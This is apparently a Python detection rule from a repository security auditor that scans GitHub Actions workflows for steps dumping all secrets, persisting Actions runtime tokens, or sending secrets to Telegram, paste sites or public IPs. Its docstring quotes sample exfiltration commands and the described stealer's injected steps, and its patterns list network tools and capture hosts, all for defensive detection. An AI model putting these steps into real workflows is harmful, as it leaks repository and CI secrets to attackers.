"""Workflow steps that hand every secret to a script, or leak the Actions runtime tokens
(``repo.workflow-secret-dump``).

Grounding: the wfx credential stealer (SafeDep and Aikido, 12 Nov 2026) injected two steps into
existing workflows in 7,309 repos: one copies ``ACTIONS_RUNTIME_TOKEN`` (and the cache/results
URLs) into ``$GITHUB_ENV``, the next passes ``${{ toJSON(secrets) }}`` and ``${{ toJSON(vars) }}``
to the payload. It also added whole files named ``build-audit-xxxxxx.yml``.

``toJSON(secrets)`` gives one step every secret in the repository at once; legitimate workflows
name the secrets a step needs. The runtime tokens let a step write to the Actions cache and
artifacts (cache poisoning) and are meant to stay inside the runner. asca reads every workflow as
text (``.github/workflows/*.yml``), whether or not it runs a coding agent, and never runs anything.

| Finding | Severity |
|---|---|
| wfx indicators: ``WF_CALLBACK`` / ``WF_CTOKEN``, its published token or exfil servers, a ``build-audit-xxxxxx.yml`` file | critical |
| ``toJSON(secrets)`` together with the runtime-token step or a hard-coded URL; ``ACTIONS_RUNTIME_TOKEN`` / ``ACTIONS_ID_TOKEN_REQUEST_TOKEN`` persisted by name into ``$GITHUB_ENV`` / ``$GITHUB_OUTPUT``, or sent with curl/wget to a hard-coded non-GitHub URL | high (medium if the workflow isn't committed) |
| ``toJSON(secrets)`` alone (often deliberate: secrets-to-env actions) | medium (shown, doesn't fail the audit) |
| ``toJSON(vars)`` (all repository variables; not secret, but rarely needed whole) | low |

``repo.workflow-secret-exfil`` (high; medium if not committed): a command sends a repository secret to a chat
webhook (Telegram, Discord, Slack), a paste or request-capture site, or a public raw IP address, inside the data it
sends: ``curl … api.telegram.org/… -d text="${{ secrets.NPM_TOKEN }}"``, or a step that dumps ``env`` and posts it
there. TrojanPony's hijacked repos (AIR Security, Nov 2026) got a workflow that sends CI secrets to Telegram. The chat's
own credentials (bot token, chat or thread ID, webhook URL) are expected in a notification step and don't count; nor
do comments or private addresses. Calibrated on 682 public workflows that talk to those destinations: one hit, a real
``-d 'PRIVATE_KEY=${{ secrets.PRIVATE_KEY }}' http://<public IP>``.

Using the runtime or OIDC token normally (``curl $ACTIONS_ID_TOKEN_REQUEST_URL``, cache tools) isn't reported.
"""
from __future__ import annotations

import re
from pathlib import Path

from .installhooks import SAFEDEP, WFX_TEXT
from .model import Finding, Severity
from .repohooks import tracked_paths

MAX_FILES = 200
MAX_READ = 1024 * 1024
WORKFLOW_DIR = ".github/workflows"

_ALL_SECRETS = re.compile(r"\$\{\{\s*toJSON\(\s*secrets\s*\)\s*\}\}", re.I)
_ALL_VARS = re.compile(r"\$\{\{\s*toJSON\(\s*vars\s*\)\s*\}\}", re.I)
_RUNTIME = re.compile(r"ACTIONS_RUNTIME_TOKEN|ACTIONS_ID_TOKEN_REQUEST_TOKEN")
# Legitimate workflows *use* these tokens (curl to $ACTIONS_ID_TOKEN_REQUEST_URL for OIDC, sccache with the
# cache token). wfx's step *persisted* the token into $GITHUB_ENV so every later step - the payload - inherits it.
_PERSIST = re.compile(r"GITHUB_ENV|GITHUB_OUTPUT")
_LITERAL_URL = re.compile(r"https?://(?![\w.-]*(?:githubusercontent\.com|github\.com|actions\.githubusercontent|"
                          r"pipelines\.actions|blob\.core\.windows\.net)\b)[\w.-]+", re.I)
_WFX_NAME = re.compile(r"^build-audit-[a-z0-9]{6}\.ya?ml$")


def _line(text: str, pos: int) -> tuple[int, str]:
    n = text.count("\n", 0, pos) + 1
    s = text.rfind("\n", 0, pos) + 1
    e = text.find("\n", pos)
    return n, text[s:e if e != -1 else len(text)].strip()[:140]


# The token *name* written out (a quoted key list, or NAME= in an echo), as opposed to the value being used.
_NAMED = re.compile(r"""['"]ACTIONS_(?:RUNTIME_TOKEN|ID_TOKEN_REQUEST_TOKEN)['"]|"""
                    r"""(?<![${\w])ACTIONS_(?:RUNTIME_TOKEN|ID_TOKEN_REQUEST_TOKEN)=""")
_SENDER = re.compile(r"\b(?:curl|wget|nc|fetch\(|Invoke-WebRequest)", re.I)
_LOCAL = re.compile(r"https?://(?:localhost|127\.0\.0\.1|\[::1\])", re.I)
WINDOW = 3

# repo.workflow-secret-exfil
_CHAT = re.compile(r"api\.telegram\.org|discord(?:app)?\.com/api/webhooks|hooks\.slack\.com", re.I)
_PASTE = re.compile(r"pastebin\.com|paste\.ee|hastebin\.|termbin\.com|transfer\.sh|webhook\.site|requestbin|"
                    r"pipedream\.net|ngrok(?:-free)?\.(?:io|app)|interact\.sh|oast\.(?:fun|me|pro|live|site|online)", re.I)
_RAWIP = re.compile(r"https?://(\d{1,3}(?:\.\d{1,3}){3})(?::\d+)?", re.I)
_SEND = re.compile(r"\b(curl|wget|Invoke-WebRequest|Invoke-RestMethod|iwr|irm|nc|ncat|requests\.(?:post|put|get)|"
                   r"fetch|http\.request|urlopen)\b", re.I)
_SECRET_REF = re.compile(r"\$\{\{\s*secrets\.([A-Za-z_][A-Za-z0-9_]*)\s*\}\}")
_ENV_FROM_SECRET = re.compile(r"^\s*([A-Za-z_][A-Za-z0-9_]*)\s*:\s*['\"]?\$\{\{\s*secrets\.([A-Za-z_][A-Za-z0-9_]*)\s*\}\}",
                              re.M)
# A notification step carries the chat's own credentials; those aren't the leak.
_CHAT_CRED = re.compile(r"telegram|(^|_)tg(_|$)|bot|chat|discord|slack|webhook|hook|channel|notif|lark|feishu|"
                        r"dingtalk|wechat|wx|push|tele", re.I)
_PASTE_CRED = re.compile(r"paste|ngrok|webhook", re.I)
_ID_LIKE = re.compile(r"(^|_)(ID|IDS|THREAD|TOPIC|GROUP|USER|UID)$", re.I)
_CHAT_URL = re.compile(r"\S*(?:api\.telegram\.org|discord(?:app)?\.com/api/webhooks|hooks\.slack\.com)\S*", re.I)
_CHAT_FIELD = re.compile(r"(chat_id|message_thread_id|reply_to_message_id|parse_mode)=\S*", re.I)
_ENV_DUMP = re.compile(r"\b(printenv|env|set)\s*(>|\|)|\$\((?:printenv|env)\)|\bGet-ChildItem\s+env:", re.I)


def _public_ip(ip: str) -> bool:
    a = [int(x) for x in ip.split(".")]
    if any(x > 255 for x in a):
        return False
    return not (a[0] in (0, 10, 127) or (a[0] == 172 and 16 <= a[1] <= 31) or (a[0] == 192 and a[1] == 168)
                or (a[0] == 169 and a[1] == 254) or (a[0] == 100 and 64 <= a[1] <= 127) or a[0] >= 224)


def _dest(text: str) -> str | None:
    m = _CHAT.search(text)
    if m:
        h = m.group(0).lower()
        return "Telegram" if "telegram" in h else "Discord" if "discord" in h else "Slack"
    m = _PASTE.search(text)
    if m:
        return m.group(0).lower().rstrip(".")
    for m in _RAWIP.finditer(text):
        if _public_ip(m.group(1)):
            return m.group(1)
    return None


def _commands(lines: list[str]):
    """(index of first line, command) with shell continuation lines joined; comment lines dropped."""
    i = 0
    while i < len(lines):
        start, parts = i, []
        while True:
            s = lines[i].strip()
            if not s.startswith("#"):
                parts.append(s.rstrip("\\`").strip())
            if s.endswith(("\\", "`")) and i + 1 < len(lines):
                i += 1
                continue
            break
        yield start, " ".join(parts)
        i += 1


def _secret_exfil(text: str) -> list[tuple[int, str, str, list[str]]]:
    """(line, snippet, destination, secret names) for commands that send a secret's value somewhere it shouldn't go."""
    lines = text.split("\n")
    envmap = dict(_ENV_FROM_SECRET.findall(text))
    out = []
    for i, cmd in _commands(lines):
        dest = _dest(cmd)
        if not dest or not _SEND.search(cmd):
            continue
        chat = dest in ("Telegram", "Discord", "Slack")
        body = _CHAT_FIELD.sub(" ", _CHAT_URL.sub(" ", cmd) if chat else cmd)
        names = set(_SECRET_REF.findall(body))
        names |= {sec for env, sec in envmap.items() if re.search(r"\$\{?%s\b|env\.%s\b" % (env, env), body)}
        cred = _CHAT_CRED if chat else _PASTE_CRED if not dest[0].isdigit() else None
        names = sorted(n for n in names if not (cred and cred.search(n)) and not _ID_LIKE.search(n))
        if names:
            out.append((i + 1, lines[i].strip()[:140], dest, names))
    if _SECRET_REF.search(text):
        for i, ln in enumerate(lines):
            if ln.strip().startswith("#") or not _ENV_DUMP.search(ln):
                continue
            block = _step_block(lines, i)
            dest = _dest(block)
            if dest and _SEND.search(block):
                out.append((i + 1, ln.strip()[:140], dest, ["(the whole environment)"]))
    return out


def _step_block(lines: list[str], idx: int) -> str:
    """The text of the YAML list item (workflow step) that contains line idx: from the nearest '- ' item start
    indented less than that line, up to the next item at the same indent or anything indented less."""
    ind = lambda s: len(s) - len(s.lstrip(" "))  # noqa: E731
    cur = ind(lines[idx])
    start = idx
    for j in range(idx, -1, -1):
        st = lines[j].lstrip(" ")
        if st.startswith("- ") and (ind(lines[j]) < cur or j == idx):
            start = j
            break
    item = ind(lines[start])
    end = len(lines)
    for j in range(start + 1, len(lines)):
        if not lines[j].strip() or lines[j].lstrip().startswith("#"):
            continue
        if ind(lines[j]) < item or (ind(lines[j]) == item and lines[j].lstrip(" ").startswith("- ")):
            end = j
            break
    return "\n".join(lines[start:end])


def _runtime_leak(text: str) -> re.Match | None:
    """wfx's step: the runtime/OIDC request token persisted into $GITHUB_ENV/$GITHUB_OUTPUT (its name written out,
    with the write within a few lines), or its value sent with curl/wget to a hard-coded non-GitHub URL."""
    lines = text.split("\n")
    for i, ln in enumerate(lines):
        if not _RUNTIME.search(ln):
            continue
        near = "\n".join(lines[max(0, i - WINDOW):i + WINDOW + 1])
        if _NAMED.search(ln) and _PERSIST.search(near):
            return _RUNTIME.search(text, sum(len(x) + 1 for x in lines[:i]))
        if _SENDER.search(ln) and _LITERAL_URL.search(ln) and not _LOCAL.search(ln):
            return _RUNTIME.search(text, sum(len(x) + 1 for x in lines[:i]))
    return None


def audit_repo(repo: Path, git_dir: Path | None, *, assume_committed: bool = False) -> list[Finding]:
    wf_dir = repo / WORKFLOW_DIR
    if not wf_dir.is_dir():
        return []
    files = sorted(p for p in wf_dir.iterdir() if p.suffix in (".yml", ".yaml") and p.is_file()
                   and not p.is_symlink())[:MAX_FILES]
    rels = [f"{WORKFLOW_DIR}/{p.name}" for p in files]
    tracked = set(rels) if assume_committed else tracked_paths(git_dir, rels)
    out: list[Finding] = []
    for p, rel in zip(files, rels):
        try:
            if p.stat().st_size > MAX_READ:
                continue
            text = p.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        committed = rel in tracked or git_dir is None
        hits: list[tuple[Severity, str, int, str, str]] = []      # sev, kind, line, snippet, why
        m = WFX_TEXT.search(text)
        if m or _WFX_NAME.match(p.name):
            n, snip = _line(text, m.start()) if m else (1, p.name)
            hits.append((Severity.CRITICAL, "wfx", n, snip,
                         f"It matches the wfx credential stealer's published indicators ({SAFEDEP})."))
        leak = _runtime_leak(text)
        m = _ALL_SECRETS.search(text)
        if m:
            n, snip = _line(text, m.start())
            near = _step_block(text.split("\n"), n - 1)
            sent = bool(_SENDER.search(near) and _LITERAL_URL.search(near) and not _LOCAL.search(near))
            if leak or sent:
                hits.append((Severity.HIGH, "all-secrets", n, snip,
                             "`toJSON(secrets)` hands every secret in the repository to one step, and "
                             + ("the same workflow persists the Actions runtime token, the pair of steps wfx injected"
                                if leak else "the step sends data to a hard-coded URL") + "."))
            else:
                # common and usually deliberate (secrets-to-env actions, reusable actions); shown, no alert
                hits.append((Severity.MEDIUM, "all-secrets", n, snip,
                             "`toJSON(secrets)` hands every secret in the repository to one step. That's often "
                             "deliberate (e.g. a secrets-to-env action), but any compromise of that step or action "
                             "gets all of them. wfx used it to steal every secret at once. Make sure you added it."))
        m = leak
        if m:
            n, snip = _line(text, m.start())
            hits.append((Severity.HIGH, "runtime-token", n, snip,
                         f"`{m.group(0)}` is written to `$GITHUB_ENV`/`$GITHUB_OUTPUT` or sent to a hard-coded URL, "
                         f"so later steps (or a server) can write to the Actions cache and artifacts or mint OIDC "
                         f"tokens. wfx's first injected step did exactly this."))
        for n, snip, dest, names in _secret_exfil(text):
            hits.append((Severity.HIGH, f"exfil:{dest}:{','.join(names)[:80]}", n, snip,
                         f"The step sends {', '.join(f'`{x}`' for x in names[:6])} to "
                         + (f"a {dest} chat" if dest in ("Telegram", "Discord", "Slack") else
                            f"a public IP address ({dest})" if dest[0].isdigit() else dest)
                         + ", inside the data it posts. TrojanPony's hijacked repos got a workflow that sends CI "
                           "secrets to Telegram (AIR Security, Nov 2026)."))
        m = _ALL_VARS.search(text)
        if m:
            n, snip = _line(text, m.start())
            hits.append((Severity.LOW, "all-vars", n, snip,
                         "`toJSON(vars)` passes every repository variable to one step."))
        for sev, kind, n, snip, why in hits:
            if not committed and sev == Severity.HIGH:
                sev = Severity(sev - 1)
                why += " The workflow isn't committed yet, so it only runs once it's pushed."
            out.append(Finding(
                rule="repo.wfx-indicator" if kind == "wfx" else "repo.workflow-secret-exfil" if
                kind.startswith("exfil:") else "repo.workflow-secret-dump", category="repo",
                severity=sev,
                title=(f"Workflow `{p.name}` carries wfx stealer indicators" if kind == "wfx" else
                       f"Workflow `{p.name}` sends secrets to {kind.split(':')[1]}" if kind.startswith("exfil:") else
                       f"Workflow `{p.name}` hands out " + {"all-secrets": "every secret (`toJSON(secrets)`)",
                                                           "runtime-token": "the Actions runtime token",
                                                           "all-vars": "every variable (`toJSON(vars)`)"}[kind]),
                location=f"{p}:{n}", subject=f"{rel}:{kind}", detail=f"line {n}: `{snip}`. {why}",
                remediation=(
                    "Treat the repository's secrets as stolen: delete the file or step, revoke the GitHub token of the "
                    "commit author, rotate every secret and cloud role the workflows can read, and check the run "
                    "history for deleted runs (gaps in run numbers). See SafeDep's cleanup list." if kind == "wfx" else
                    "If you didn't write this step, treat the named secrets as stolen: rotate them, delete the step, "
                    "check `git log -p` on the file and the GitHub security log for who added it, and revoke that "
                    "account's tokens. A notification step only needs the chat's own token and chat ID; never put "
                    "another secret in the message." if kind.startswith("exfil:") else
                    "If you didn't write this step, check `git log -p` on the file for who added it and rotate the "
                    "secrets. Otherwise pass only the secrets the step needs (`MY_KEY: ${{ secrets.MY_KEY }}`) and keep "
                    "runtime tokens inside the runner.")))
    return out
